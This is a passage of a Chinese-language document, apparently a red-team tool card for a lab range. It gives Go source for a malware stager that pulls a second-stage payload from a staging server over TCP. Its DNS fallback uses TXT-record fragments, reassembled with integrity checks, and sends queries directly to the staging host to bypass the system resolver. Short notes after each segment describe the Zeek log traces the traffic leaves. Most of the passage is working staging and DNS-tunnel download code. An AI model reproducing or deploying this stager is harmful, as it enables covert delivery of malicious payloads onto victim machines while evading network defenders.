		if d, ok := tok.(json.Delim); ok {
			if len(stack) == 0 {
				if d != '{' {
					return nil, &cardError{3, "E_JSON", "top-level JSON must be an object"}
				}
				stack = append(stack, d)
				expectKey = true
				continue
			}
			if d == '{' || d == '[' {
				stack = append(stack, d)
				if len(stack) == 2 {
					expectKey = true
				}
			} else {
				// 闭合容器；回到顶层时说明一个顶层值已结束
				stack = stack[:len(stack)-1]
				if len(stack) == 1 {
					expectKey = true
				}
			}
			continue
		}
		// 根对象已闭合后仍出现标量，说明存在尾随内容
		if len(stack) == 0 {
			return nil, &cardError{3, "E_JSON", "trailing content after JSON object"}
		}
		// 顶层对象内严格区分「键」与「值」位置
		if len(stack) == 1 {
			if expectKey {
				key, ok := tok.(string)
				if !ok {
					return nil, &cardError{3, "E_JSON", "top-level key must be a string"}
				}
				if seen[key] {
					return nil, &cardError{3, "E_JSON", "duplicate JSON key"}
				}
				seen[key], expectKey = true, false
			} else {
				expectKey = true // 顶层标量值消费完毕
			}
		}
	}
	// 栈必须恰好回到空
	if len(stack) != 0 {
		return nil, &cardError{3, "E_JSON", "unbalanced JSON object"}
	}
	var obj map[string]json.RawMessage
	// 二次反序列化仅取值；重复键已由 Token 扫描排除
	if err := json.Unmarshal(data, &obj); err != nil || obj == nil {
		return nil, &cardError{3, "E_JSON", "top-level JSON must be an object"}
	}
	return obj, nil
}
```
条件：见卡头前提；命令行值优先于 `CSKF_*`，环境变量优先于 JSON；默认 `./cskf.json` 不存在跳过文件层，显式 `--config` 或 `CSKF_CONFIG` 指定但不存在退出 1。
检测/噪声：无独立网络行为，随主流程（配置合并）触发；只记录错误短码，不打印配置内容、载荷或凭据；非法配置被拒时进程在建立任何连接前退出。

### 4. JSON 字段合并、格式校验与最终配置校验

本段把 JSON 顶层字段按 `cliSet` 保护规则合并进 `Config`（`role` 仅命令行指定，JSON 中的未知字段只计数并在 `WARN` 记数量），随后集中校验主机、域、端口、超时、上限、路径与日志级别。JSON 字段类型不符归 `E_VERIFY`（3），取值越界或格式非法归 `E_ARG`（1）。

以下代码块为第 4/15 段（JSON 字段应用与校验函数）。

```go
// TCP与DNS_stager拉取.go 第 4/15 段：JSON 字段合并、格式校验与最终配置校验
// applyJSON：把未被命令行显式设置的已知字段写入 cfg；返回未知字段数量供 run 记 WARN。
// 输入 raw 为顶层字段映射；JSON 字段类型不符返回 E_VERIFY(3)，不回显字段值。
func applyJSON(cfg *Config, raw map[string]json.RawMessage) (int, error) {
	unknown := 0
	// 字符串字段：反序列化失败说明类型不符（如给出数字而非字符串）
	for _, item := range []struct {
		key string
		dst *string
	}{
		{"staging_host", &cfg.StagingHost},
		{"stage_zone", &cfg.StageZone},
		{"stage2_path", &cfg.Stage2Path},
		{"log_level", &cfg.LogLevel},
	} {
		v, ok := raw[item.key]
		if !ok || cfg.cliSet[item.key] {
			continue // 未提供或被命令行显式键保护时跳过
		}
		if err := json.Unmarshal(v, item.dst); err != nil {
			return unknown, &cardError{3, "E_VERIFY", "JSON field " + item.key + " must be a string"}
		}
	}
	// 整型字段：端口、超时与上限共用解析，拒绝字符串、浮点与布尔写法
	for _, item := range []struct {
		key string
		dst *int
	}{
		{"staging_port", &cfg.StagingPort},
		{"stage_connect_timeout_ms", &cfg.StageConnectTimeoutMs},
		{"dns_timeout_ms", &cfg.DNSTimeoutMs},
		{"max_stage2_bytes", &cfg.MaxStage2Bytes},
	} {
		v, ok := raw[item.key]
		if !ok || cfg.cliSet[item.key] {
			continue
		}
		var n int
		if err := json.Unmarshal(v, &n); err != nil {
			return unknown, &cardError{3, "E_VERIFY", "JSON field " + item.key + " must be an integer"}
		}
		*item.dst = n
	}
	// 未知字段只计数，不回显字段名或值
	for k := range raw {
		if !cfg.cliSet[k] && !knownJSONKey(k) {
			unknown++
		}
	}
	return unknown, nil
}

// knownJSONKey：枚举本卡读取的 JSON 字段名；role 仅支持命令行指定，不进入 JSON 字段表。
func knownJSONKey(k string) bool {
	switch k {
	case "staging_host", "staging_port", "stage_zone", "stage_connect_timeout_ms",
		"dns_timeout_ms", "max_stage2_bytes", "stage2_path", "log_level":
		return true
	}
	return false
}

// validHost：校验 <STAGING_HOST> 为 IPv4/IPv6 字面量或 ASCII 主机名，不含端口、路径与空白。
func validHost(s string) bool {
	// 长度与空白/路径字符先拒；IPv6 字面量含冒号故在 IP 解析之后才检查冒号
	if len(s) < 1 || len(s) > 253 || strings.ContainsAny(s, " \t\r\n/") {
		return false
	}
	if net.ParseIP(s) != nil {
		return true // IPv4 与 IPv6 字面量直接放行
	}
	if strings.Contains(s, ":") {
		return false
	}
	// 其余按 DNS 主机名逐标签检查字符集与首尾连字符
	for _, label := range strings.Split(s, ".") {
		if len(label) < 1 || len(label) > 63 || label[0] == '-' || label[len(label)-1] == '-' {
			return false
		}
		for i := 0; i < len(label); i++ {
			c := label[i]
			if !((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '-') {
				return false
			}
		}
	}
	return true
}

// validStageZone：校验 <STAGE_ZONE> 为小写 FQDN（≤253 字符、各标签 1–63 字符、不以连字符开头/结尾、非 IP）。
func validStageZone(s string) bool {
	if len(s) < 3 || len(s) > 253 || s != strings.ToLower(s) || net.ParseIP(s) != nil {
		return false
	}
	for _, label := range strings.Split(s, ".") {
		if len(label) < 1 || len(label) > 63 || label[0] == '-' || label[len(label)-1] == '-' {
			return false
		}
		for i := 0; i < len(label); i++ {
			c := label[i]
			if !((c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-') {
				return false
			}
		}
	}
	return true
}

// validStage2Path：校验 <STAGE2_PATH> 长度 ≤260、非空、不以分隔符结尾，并拒绝任何 ".." 路径段越出工作目录。
func validStage2Path(p string) bool {
	if len(p) < 1 || len(p) > maxPathLen || strings.ContainsRune(p, 0) || p == "." || p == ".." {
		return false
	}
	if strings.HasSuffix(p, "/") || strings.HasSuffix(p, "\\") {
		return false
	}
	for _, seg := range strings.FieldsFunc(p, func(r rune) bool { return r == '/' || r == '\\' }) {
		if seg == ".." {
			return false
		}
	}
	return true
}

// validateConfig：集中校验四层合并后的最终配置；取值越界或格式非法统一返回 E_ARG(1)。
func validateConfig(cfg *Config) error {
	if cfg.Role != "client" && cfg.Role != "server" {
		return &cardError{1, "E_ARG", "invalid --role (client|server)"}
	}
	if !validHost(cfg.StagingHost) {
		return &cardError{1, "E_ARG", "invalid <STAGING_HOST>"}
	}
	if !validStageZone(cfg.StageZone) {
		return &cardError{1, "E_ARG", "invalid <STAGE_ZONE>"}
	}
	if cfg.StagingPort < 1 || cfg.StagingPort > 65535 {
		return &cardError{1, "E_ARG", "<STAGING_PORT> out of 1..65535"}
	}
	if cfg.StageConnectTimeoutMs < 50 || cfg.StageConnectTimeoutMs > 60000 {
		return &cardError{1, "E_ARG", "<STAGE_CONNECT_TIMEOUT_MS> out of 50..60000"}
	}
	if cfg.DNSTimeoutMs < 50 || cfg.DNSTimeoutMs > 60000 {
		return &cardError{1, "E_ARG", "<DNS_TIMEOUT_MS> out of 50..60000"}
	}
	if cfg.MaxStage2Bytes < 1 || cfg.MaxStage2Bytes > 1048576 {
		return &cardError{1, "E_ARG", "<MAX_STAGE2_BYTES> out of 1..1048576"}
	}
	if !validStage2Path(cfg.Stage2Path) {
		return &cardError{1, "E_ARG", "invalid <STAGE2_PATH>"}
	}
	// 日志级别必须是 D02 四个枚举之一
	switch cfg.LogLevel {
	case "DEBUG", "INFO", "WARN", "ERROR":
	default:
		return &cardError{1, "E_ARG", "invalid <LOG_LEVEL>"}
	}
	return nil
}
```
条件：见卡头前提；JSON 值为 `null` 时标准 `json.Unmarshal` 不改变目标字段（保留低优先级层取值），属可接受行为。
检测/噪声：无独立网络行为，随主流程（配置合并）触发；未知字段仅记数量，不打印字段名或值；校验失败在连接前退出。

### 5. JSON Lines 日志器与错误输出

本段实现 D02 第 4 节的日志器：固定字段每行必出，可选字段用指针与 `omitempty` 避免 `null` 占位，按 `<LOG_LEVEL>` 过滤，`msg` 清理换行并截断到 256 字符内后整行写 `stderr`。`fatalErr` 把 `cardError` 的退出码与短码统一落到 `fatal` 事件。

以下代码块为第 5/15 段（日志结构与输出方法）。

```go
// TCP与DNS_stager拉取.go 第 5/15 段：JSON Lines 日志器与错误输出
// logFields 汇总一条日志的可选与必填字段；bytes/duration 用指针区分「未填」与「值为 0」。
type logFields struct {
	level, event, msg, errStr, remote string
	rc                                int
	bytes, duration                   *int
}

// logRecord 按 D02 第 4.1 节定义 JSON Lines 字段顺序；omitempty 保证不写 null 占位。
type logRecord struct {
	TS         string `json:"ts"`
	Level      string `json:"level"`
	Component  string `json:"component"`
	Event      string `json:"event"`
	SessionID  string `json:"session_id"`
	TaskID     string `json:"task_id"`
	RC         int    `json:"rc"`
	Msg        string `json:"msg"`
	Err        string `json:"err,omitempty"`
	RemoteAddr string `json:"remote_addr,omitempty"`
	Bytes      *int   `json:"bytes,omitempty"`
	DurationMS *int   `json:"duration_ms,omitempty"`
}

// Logger 串行化 JSON Lines 写入；levelNum 是最小输出级别（DEBUG=0..ERROR=3）。
type Logger struct {
	mu       sync.Mutex
	levelNum int
	w        io.Writer
}

// logLevelNum：把 D02 日志级别枚举映射为数值，未知级别回退 INFO。
func logLevelNum(level string) int {
	switch level {
	case "DEBUG":
		return 0
	case "INFO":
		return 1
	case "WARN":
		return 2
	case "ERROR":
		return 3
	default:
		return 1
	}
}

// newLogger：构造日志器，输出目标通常是 os.Stderr，由调用方重定向到受控文件。
func newLogger(level string, w io.Writer) *Logger {
	return &Logger{levelNum: logLevelNum(level), w: w}
}

// clampMsg：按 rune 截断 msg 至 D02 的 256 字符上限并去掉换行，保证单行 JSON。
func clampMsg(s string) string {
	s = strings.NewReplacer("\r", " ", "\n", " ").Replace(s)
	r := []rune(s)
	if len(r) > maxLogMsgBytes {
		r = r[:maxLogMsgBytes]
	}
	return string(r)
}

// emit：按级别过滤后序列化一条 JSON Lines 记录；序列化失败静默跳过，不影响主流程。
// 输入 f 含事件名、rc（0–4）与可选错误/远端/字节字段；本卡无会话与任务上下文，恒写空串。
func (l *Logger) emit(f logFields) {
	// 低于配置级别的消息直接返回，不做格式化
	if logLevelNum(f.level) < l.levelNum {
		return
	}
	// 时间戳固定 RFC 3339 UTC 毫秒带 Z，component 固定 stager
	rec := logRecord{
		TS:         time.Now().UTC().Format("2006-01-02T15:04:05.000Z"),
		Level:      f.level,
		Component:  "stager",
		Event:      f.event,
		SessionID:  "",
		TaskID:     "",
		RC:         f.rc,
		Msg:        clampMsg(f.msg),
		Err:        f.errStr,
		RemoteAddr: f.remote,
		Bytes:      f.bytes,
		DurationMS: f.duration,
	}
	line, err := json.Marshal(rec)
	if err != nil {
		return
	}
	// 持锁写整行，避免并发 goroutine 交叉写出半行
	l.mu.Lock()
	defer l.mu.Unlock()
	_, _ = l.w.Write(append(line, '\n'))
}

// fatalErr：把 *cardError 的退出码与「短码: 原因」写成 ERROR 级 fatal 事件。
func (l *Logger) fatalErr(e *cardError) {
	l.emit(logFields{level: "ERROR", event: "fatal", rc: e.code, msg: "aborted", errStr: e.Error()})
}
```
条件：见卡头前提；`stderr` 归调用方重定向并限制为仅当前用户可读写，日志文件用完删除、不入库。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、长度与短码，不含完整载荷、摘要原文或真实凭据；写日志失败不影响退出码。

### 6. TCP 帧编解码与 CRC32、SHA-256 校验

本段定义线上 TCP 帧格式并实现 `encodeTCPFrame`/`parseTCPFrame`：帧头为 4 字节大端总长 `N`（仅载荷字节数）加 4 字节大端 CRC32，随后 `body = 32 B SHA-256(payload) + N 字节 payload`，CRC32 覆盖整个 `body`。解析时先拒绝 `N=0` 或超过 `<MAX_STAGE2_BYTES>`，再校验 CRC32 与摘要，错误分别归 `E_NET`/`E_FRAME`/`E_VERIFY`。

以下代码块为第 6/15 段（帧封装、解析与校验）。

```go
// TCP与DNS_stager拉取.go 第 6/15 段：TCP 帧封装/解析与 CRC32、SHA-256 校验
// 帧格式（大端）：[4B 总长 N=载荷字节数][4B CRC32(body)][32B SHA-256(payload)][N 字节 payload]。
// 其中 body = 32B 摘要 + N 字节载荷，CRC32 覆盖整个 body；N 必须在 1..maxBytes 内。
// encodeTCPFrame：把载荷封装为服务端整帧；输入 payload 与上限 maxBytes，空或超限返回 E_FRAME(3)。
func encodeTCPFrame(payload []byte, maxBytes int) ([]byte, error) {
	if len(payload) < 1 || len(payload) > maxBytes {
		return nil, &cardError{3, "E_FRAME", fmt.Sprintf("payload length %d out of 1..%d", len(payload), maxBytes)}
	}
	// body 前 32 字节为载荷 SHA-256，其后为原始载荷
	body := make([]byte, digestBytes+len(payload))
	sum := sha256.Sum256(payload)
	copy(body[:digestBytes], sum[:])
	copy(body[digestBytes:], payload)
	// 帧头写大端总长（仅载荷长度）与 body 的 CRC-32 IEEE
	frame := make([]byte, tcpHeaderBytes+len(body))
	binary.BigEndian.PutUint32(frame[0:4], uint32(len(payload)))
	binary.BigEndian.PutUint32(frame[4:8], crc32.ChecksumIEEE(body))
	copy(frame[tcpHeaderBytes:], body)
	return frame, nil
}

// parseTCPFrame：从 reader 读入 4B 总长 + 4B CRC32 + body 并校验；输入上限 maxBytes。
// 失败分支：读不满或连接错误 E_NET(2)，总长为 0 或超限 E_FRAME(3)，CRC32/SHA-256 不符 E_VERIFY(3)。
func parseTCPFrame(reader io.Reader, maxBytes int) ([]byte, error) {
	// 先读 8 字节帧头；不完整说明对端提前关闭或超时
	var head [tcpHeaderBytes]byte
	if _, err := io.ReadFull(reader, head[:]); err != nil {
		return nil, &cardError{2, "E_NET", "tcp frame header: " + err.Error()}
	}
	n := binary.BigEndian.Uint32(head[0:4])
	wantCRC := binary.BigEndian.Uint32(head[4:8])
	// 总长为 0 或超过 <MAX_STAGE2_BYTES> 时在分配 body 之前拒绝，避免按虚假长度占内存
	if n == 0 || int(n) > maxBytes {
		return nil, &cardError{3, "E_FRAME", fmt.Sprintf("declared length %d out of 1..%d", n, maxBytes)}
	}
	// body 固定为 32 字节摘要加 N 字节载荷
	body := make([]byte, digestBytes+int(n))
	if _, err := io.ReadFull(reader, body); err != nil {
		return nil, &cardError{2, "E_NET", "tcp frame body: " + err.Error()}
	}
	// 先核 CRC32 再看摘要，区分传输损坏与内容不符
	if got := crc32.ChecksumIEEE(body); got != wantCRC {
		return nil, &cardError{3, "E_VERIFY", fmt.Sprintf("CRC32 mismatch: want %08x got %08x", wantCRC, got)}
	}
	sum := sha256.Sum256(body[digestBytes:])
	if !bytes.Equal(sum[:], body[:digestBytes]) {
		return nil, &cardError{3, "E_VERIFY", "SHA-256 mismatch between digest and payload"}
	}
	// 返回载荷副本，避免调用方意外改写读缓冲
	out := append([]byte(nil), body[digestBytes:]...)
	return out, nil
}
```
条件：见卡头前提；`maxBytes` 取 `<MAX_STAGE2_BYTES>`，客户端与服务端使用同一上限值；帧头与 `body` 均为大端写法，C++ 变体须逐字节一致。
检测/噪声：无独立网络行为，随主流程（客户端 `pullTCP`、服务端 `serveTCP`、`--selftest`）触发；非法长度在分配 `body` 前被拒，CRC32/SHA-256 校验失败只产生本地 `fatal`/`stage2.failed` 日志，不写出文件。

### 7. DNS TXT 分片串编解码与整段重组

本段实现 DNS 回退通道的分片串格式：每个分片是一个 ≤255 字节的 TXT character-string `cskf|<seq>|<totalChunks>|<totalBytes>|<sha256hex>|<base32 无填充>`，原始分片固定 96 字节（编码后 154 字符），整串最大 244 字节。`parseFragment` 校验字段数、序号、摘要、总长上限、分片数与解码后块长；`buildFragments` 与 `assembleStage` 分别是服务端切分与客户端重组校验。

以下代码块为第 7/15 段（分片编解码与重组）。

```go
// TCP与DNS_stager拉取.go 第 7/15 段：DNS TXT 分片串编解码与整段重组
// 分片串格式（单个 TXT character-string，≤255 字节）：
//   cskf|<seq>|<totalChunks>|<totalBytes>|<sha256hex>|<base32-no-padding>
// 原始分片固定 96 字节（编码后 154 字符），总长 ≤244 字节；seq 0 同时充当元数据载体。
var b32NoPad = base32.StdEncoding.WithPadding(base32.NoPadding)

// fragmentMeta 是各分片必须一致共享的元数据：总分片数、总字节数与整段 SHA-256 十六进制串。
type fragmentMeta struct {
	TotalChunks int    // 分片总数，等于 96 字节块向上取整
	TotalBytes  int    // 整段载荷字节数，1..<MAX_STAGE2_BYTES>
	DigestHex   string // 整段 SHA-256 的小写十六进制串（64 字符）
}

// chunkCount：按 96 字节原始块计算分片总数，向上取整；输入总字节数，返回 ≥1 的分片数。
func chunkCount(total int) int {
	return (total + fragmentRawBytes - 1) / fragmentRawBytes
}

// encodeFragment：把单个原始分片编码为分片串；超 255 字节返回 E_FRAME(3)，不截断分片内容。
func encodeFragment(seq, totalChunks, totalBytes int, digestHex string, chunk []byte) (string, error) {
	s := fmt.Sprintf("cskf|%d|%d|%d|%s|%s", seq, totalChunks, totalBytes, digestHex, b32NoPad.EncodeToString(chunk))
	if len(s) > fragmentMaxLen {
		return "", &cardError{3, "E_FRAME", "TXT fragment exceeds 255 bytes"}
	}
	return s, nil
}

// parseFragment：解析并校验分片串；输入 s、期望 seq 与上限 maxBytes，返回元数据与原始分片字节。
// 失败分支：语法/摘要/长度/块长不符 E_VERIFY(3)，totalBytes 越界或超上限 E_FRAME(3)。
func parseFragment(s string, wantSeq, maxBytes int) (fragmentMeta, []byte, error) {
	parts := strings.Split(s, "|")
	if len(parts) != 6 || parts[0] != "cskf" {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", "fragment: bad field count or magic"}
	}
	seq, e1 := strconv.Atoi(parts[1])
	totalChunks, e2 := strconv.Atoi(parts[2])
	totalBytes, e3 := strconv.Atoi(parts[3])
	if e1 != nil || e2 != nil || e3 != nil {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", "fragment: non-integer header field"}
	}
	// 应答分片序号必须与查询 seq 一致，避免重传缓存错位时拼入错误分片
	if seq != wantSeq {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", fmt.Sprintf("fragment seq mismatch: want %d got %d", wantSeq, seq)}
	}
	// 摘要固定 64 位小写十六进制
	if len(parts[4]) != 64 {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", "fragment: digest must be 64 hex chars"}
	}
	if _, err := hex.DecodeString(parts[4]); err != nil {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", "fragment: digest is not hex"}
	}
	// 总长上限是 <MAX_STAGE2_BYTES>；超限属帧超限 E_FRAME(3)
	if totalBytes < 1 || totalBytes > maxBytes {
		return fragmentMeta{}, nil, &cardError{3, "E_FRAME", fmt.Sprintf("stage2 length %d out of 1..%d", totalBytes, maxBytes)}
	}
	// 分片数与总长必须自洽，seq 必须落在范围内
	if totalChunks < 1 || totalChunks != chunkCount(totalBytes) || seq < 0 || seq >= totalChunks {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", "fragment: chunk count or seq inconsistent"}
	}
	// base32 无填充解码失败说明串被截断或混入非法字符
	raw, err := b32NoPad.DecodeString(parts[5])
	if err != nil {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", "fragment: invalid base32"}
	}
	// 非末片必须恰好 96 字节，末片等于总长减去前面整片累计
	expected := fragmentRawBytes
	if seq == totalChunks-1 {
		expected = totalBytes - fragmentRawBytes*(totalChunks-1)
	}
	if len(raw) != expected {
		return fragmentMeta{}, nil, &cardError{3, "E_VERIFY", fmt.Sprintf("fragment: decoded %d bytes, want %d", len(raw), expected)}
	}
	return fragmentMeta{TotalChunks: totalChunks, TotalBytes: totalBytes, DigestHex: parts[4]}, raw, nil
}

// buildFragments：把整段载荷切成 96 字节分片并编码为 TXT 串数组，供服务端 TCP/UDP 与自检共用。
// 输入 payload 与上限 maxBytes；空或超限返回 E_ARG(1)（服务端源文件或自检载荷不合法）。
func buildFragments(payload []byte, maxBytes int) (fragmentMeta, []string, error) {
	if len(payload) < 1 || len(payload) > maxBytes {
		return fragmentMeta{}, nil, &cardError{1, "E_ARG", fmt.Sprintf("stage2 source size %d out of 1..%d", len(payload), maxBytes)}
	}
	// 整段只算一次摘要，所有分片携带同一 digestHex 供客户端重组后核对
	sum := sha256.Sum256(payload)
	dhex := hex.EncodeToString(sum[:])
	tc := chunkCount(len(payload))
	frags := make([]string, tc)
	for seq := 0; seq < tc; seq++ {
		// 末片按剩余长度截断，非末片恒为 96 字节
		start := seq * fragmentRawBytes
		end := start + fragmentRawBytes
		if end > len(payload) {
			end = len(payload)
		}
		s, err := encodeFragment(seq, tc, len(payload), dhex, payload[start:end])
		if err != nil {
			return fragmentMeta{}, nil, err
		}
		frags[seq] = s
	}
	return fragmentMeta{TotalChunks: tc, TotalBytes: len(payload), DigestHex: dhex}, frags, nil
}

// assembleStage：按 seq 顺序拼接所有分片并核对总长与整段 SHA-256；输入分片映射与上限 maxBytes。
// 失败分支：缺片 E_NET(2)，总长超限 E_FRAME(3)，拼接长度或摘要不符 E_VERIFY(3)。
func assembleStage(meta fragmentMeta, chunks map[int][]byte, maxBytes int) ([]byte, error) {
	if meta.TotalBytes < 1 || meta.TotalBytes > maxBytes {
		return nil, &cardError{3, "E_FRAME", fmt.Sprintf("stage2 length %d out of 1..%d", meta.TotalBytes, maxBytes)}
	}
	// 任何一片缺失都不能靠重试补齐，交由上层以 E_NET 上报
	if len(chunks) != meta.TotalChunks {
		return nil, &cardError{2, "E_NET", fmt.Sprintf("DNS reassembly missing %d of %d fragments", meta.TotalChunks-len(chunks), meta.TotalChunks)}
	}
	out := make([]byte, 0, meta.TotalBytes)
	for seq := 0; seq < meta.TotalChunks; seq++ {
		b, ok := chunks[seq]
		if !ok {
			return nil, &cardError{2, "E_NET", fmt.Sprintf("DNS reassembly missing seq=%d", seq)}
		}
		out = append(out, b...)
	}
	// 拼接总长必须等于元数据声明值
	if len(out) != meta.TotalBytes {
		return nil, &cardError{3, "E_VERIFY", fmt.Sprintf("reassembled length %d != %d", len(out), meta.TotalBytes)}
	}
	// 整段摘要与分片携带的 digestHex 比较，防止分片混用或服务端内容漂移
	sum := sha256.Sum256(out)
	if hex.EncodeToString(sum[:]) != meta.DigestHex {
		return nil, &cardError{3, "E_VERIFY", "reassembled SHA-256 mismatch"}
	}
	return out, nil
}
```
条件：见卡头前提；`fragmentRawBytes=96` 保证单串 ≤255 字节（96 字节 base32 无填充为 154 字符，加上 64 字符摘要与序号字段最大 244 字节）；`maxBytes` 同时截断 `totalBytes`。
检测/噪声：无独立网络行为，随主流程（客户端 `pullDNS`、服务端 `buildFragments`、`--selftest`）触发；分片串本身在 DNS 查询应答中经 UDP 53 传输，对应 Zeek `dns.log` 的 TXT 应答长度分布（约 200–244 字节）与固定低 TTL。

### 8. 客户端 DNS 回退拉取与缺片重查

本段实现 DNS 回退：`newStagingResolver` 构造只向 `<STAGING_HOST>:53` 发 UDP 查询的纯 Go Resolver（`PreferGo` + 自定义 `Dial`，屏蔽系统解析器与搜索域）；`pullDNS` 先取 seq 0 获得总分片数、总长与 SHA-256，再顺序取其余分片；首轮仅把网络类失败记为缺片，缺片每轮对每个仍缺的 seq 重查一次、最多 3 轮，重查后仍缺返回 `E_NET`，最后调用 `assembleStage` 校验长度与摘要。

以下代码块为第 8/15 段（Resolver、单次查询与回退编排）。

```go
// TCP与DNS_stager拉取.go 第 8/15 段：客户端 DNS 回退拉取与缺片重查
// newStagingResolver：构造只向 <STAGING_HOST>:53 发 UDP 查询的纯 Go Resolver，屏蔽系统解析器与搜索域。
// 输入 host 与单次拨号超时；返回 *net.Resolver，查询名必须带尾点以按绝对域名发送。
func newStagingResolver(host string, timeout time.Duration) *net.Resolver {
	return &net.Resolver{
		PreferGo:     true, // 强制使用 Go 内置 DNS 报文编解码，跨平台行为一致
		StrictErrors: true, // 任一解析器错误立即返回，不静默降级
		Dial: func(ctx context.Context, _, _ string) (net.Conn, error) {
			// 忽略系统 resolv.conf 给出的服务器地址，固定连接自建 staging 的 UDP 53
			return (&net.Dialer{Timeout: timeout}).DialContext(ctx, "udp", net.JoinHostPort(host, strconv.Itoa(dnsPort)))
		},
	}
}

// queryTXT：对 s<seq>.<zone>. 发一次 TXT 查询并取回第一个以 cskf| 开头的分片串。
// 输入 ctx、resolver、zone、seq 与单次超时；超时返回 E_TIMEOUT(2)，其余解析错误 E_NET(2)，无分片 E_VERIFY(3)。
func queryTXT(ctx context.Context, r *net.Resolver, zone string, seq int, timeout time.Duration) (string, error) {
	qctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	name := fmt.Sprintf("s%d.%s.", seq, zone)
	txts, err := r.LookupTXT(qctx, name)
	if err != nil {
		// 超时（context deadline 或 net.Error.Timeout）归 E_TIMEOUT，其他归 E_NET
		if errors.Is(err, context.DeadlineExceeded) {
			return "", &cardError{2, "E_TIMEOUT", fmt.Sprintf("TXT %s timed out after %dms", name, timeout.Milliseconds())}
		}
		var ne net.Error
		if errors.As(err, &ne) && ne.Timeout() {
			return "", &cardError{2, "E_TIMEOUT", fmt.Sprintf("TXT %s timed out after %dms", name, timeout.Milliseconds())}
		}
		return "", &cardError{2, "E_NET", fmt.Sprintf("TXT %s failed: %v", name, err)}
	}
	// 每条 TXT 记录可能已由多段 character-string 拼接；只认带 cskf| 前缀的分片串
	for _, t := range txts {
		if strings.HasPrefix(t, "cskf|") {
			return t, nil
		}
	}
	return "", &cardError{3, "E_VERIFY", fmt.Sprintf("TXT %s has no cskf fragment", name)}
}

// isTransientDNS：判断错误是否属于可重试的网络类（退出码 2）；帧/校验类错误立即中止。
func isTransientDNS(err error) bool {
	ce, ok := err.(*cardError)
	return ok && ce.code == 2
}

// pullDNS：DNS 回退拉取主流程；先取 seq 0 获取元数据，再顺序取片，缺片最多重查 3 轮后重组校验。
// 输入已合并配置与日志器；成功返回整段载荷，失败返回 *cardError（2 网络/超时、3 帧/校验）。
func pullDNS(cfg Config, log *Logger) ([]byte, error) {
	timeout := time.Duration(cfg.DNSTimeoutMs) * time.Millisecond
	r := newStagingResolver(cfg.StagingHost, timeout)
	bg := context.Background()
	chunks := make(map[int][]byte)
	var meta fragmentMeta
	totalChunks := 0
	// fetch 拉取并校验单个 seq 分片；首片同时确定 totalChunks 与统一元数据
	fetch := func(seq int) error {
		raw, err := queryTXT(bg, r, cfg.StageZone, seq, timeout)
		if err != nil {
			return err
		}
		m, data, err := parseFragment(raw, seq, cfg.MaxStage2Bytes)
		if err != nil {
			return err
		}
		// 首片初始化元数据；后续分片元数据不一致视为校验失败
		if totalChunks == 0 {
			meta, totalChunks = m, m.TotalChunks
		} else if m != meta {
			return &cardError{3, "E_VERIFY", "fragment metadata inconsistent across seq"}
		}
		chunks[seq] = data
		nb := len(data)
		log.emit(logFields{level: "INFO", event: "dns.query", rc: 0,
			msg: fmt.Sprintf("TXT fragment received: seq=%d of %d", seq, totalChunks), bytes: &nb})
		return nil
	}
	// seq 0 携带分片总数、总长与 SHA-256；失败直接作为 DNS 通道失败上报
	if err := fetch(0); err != nil {
		return nil, err
	}
	// 首轮顺序取回其余分片；网络类失败先留空，交重查阶段处理，非网络类错误立即中止
	for seq := 1; seq < totalChunks; seq++ {
		if err := fetch(seq); err != nil {
			if !isTransientDNS(err) {
				return nil, err
			}
			ce, _ := err.(*cardError)
			log.emit(logFields{level: "WARN", event: "dns.query.failed", rc: 2,
				msg: fmt.Sprintf("fragment missing in first pass: seq=%d", seq), errStr: ce.Error()})
		}
	}
	// 缺片最多重查 3 轮，每轮对仍缺的 seq 各发一次查询
	for round := 1; round <= maxMissingRetries; round++ {
		missing := make([]int, 0)
		for seq := 0; seq < totalChunks; seq++ {
			if _, ok := chunks[seq]; !ok {
				missing = append(missing, seq)
			}
		}
		if len(missing) == 0 {
			break // 无缺片时提前结束重查
		}
		for _, seq := range missing {
			if err := fetch(seq); err != nil {
				if !isTransientDNS(err) {
					return nil, err
				}
				ce, _ := err.(*cardError)
				log.emit(logFields{level: "WARN", event: "dns.retry.failed", rc: 2,
					msg: fmt.Sprintf("missing fragment retry failed: seq=%d round=%d", seq, round), errStr: ce.Error()})
				continue // 本轮该片失败，下一轮若仍缺再查，最多 3 轮
			}
			log.emit(logFields{level: "INFO", event: "dns.retry", rc: 0,
				msg: fmt.Sprintf("missing fragment recovered: seq=%d round=%d", seq, round)})
		}
	}
	// 重查结束仍缺片即判 DNS 通道失败，返回 E_NET(2) 由上层与 TCP 失败合并上报
	missing := 0
	for seq := 0; seq < totalChunks; seq++ {
		if _, ok := chunks[seq]; !ok {
			missing++
		}
	}
	if missing > 0 {
		return nil, &cardError{2, "E_NET", fmt.Sprintf("DNS reassembly incomplete: %d fragment(s) missing after %d retries", missing, maxMissingRetries)}
	}
	return assembleStage(meta, chunks, cfg.MaxStage2Bytes)
}
```
条件：见卡头前提；本段另需客户端能以 UDP 访问 `<STAGING_HOST>:53`，且靶场 DNS 不劫持 `.<STAGE_ZONE>` 的 TXT 查询；`PreferGo` + 自定义 `Dial` 使查询绕过系统解析器直接发往 staging。
检测/噪声：每片一次 UDP/53 TXT 查询，缺片重查会在短时间内对同一 `s<seq>.<STAGE_ZONE>` 重复查询；Zeek `dns.log` 可见 `qtype_name=TXT`、`rcode_name` 与应答长度，`conn.log` 可见 UDP/53 短连接；`dns.retry`/`dns.retry.failed` 为程序自产日志。

### 9. 客户端 TCP 优先拉取

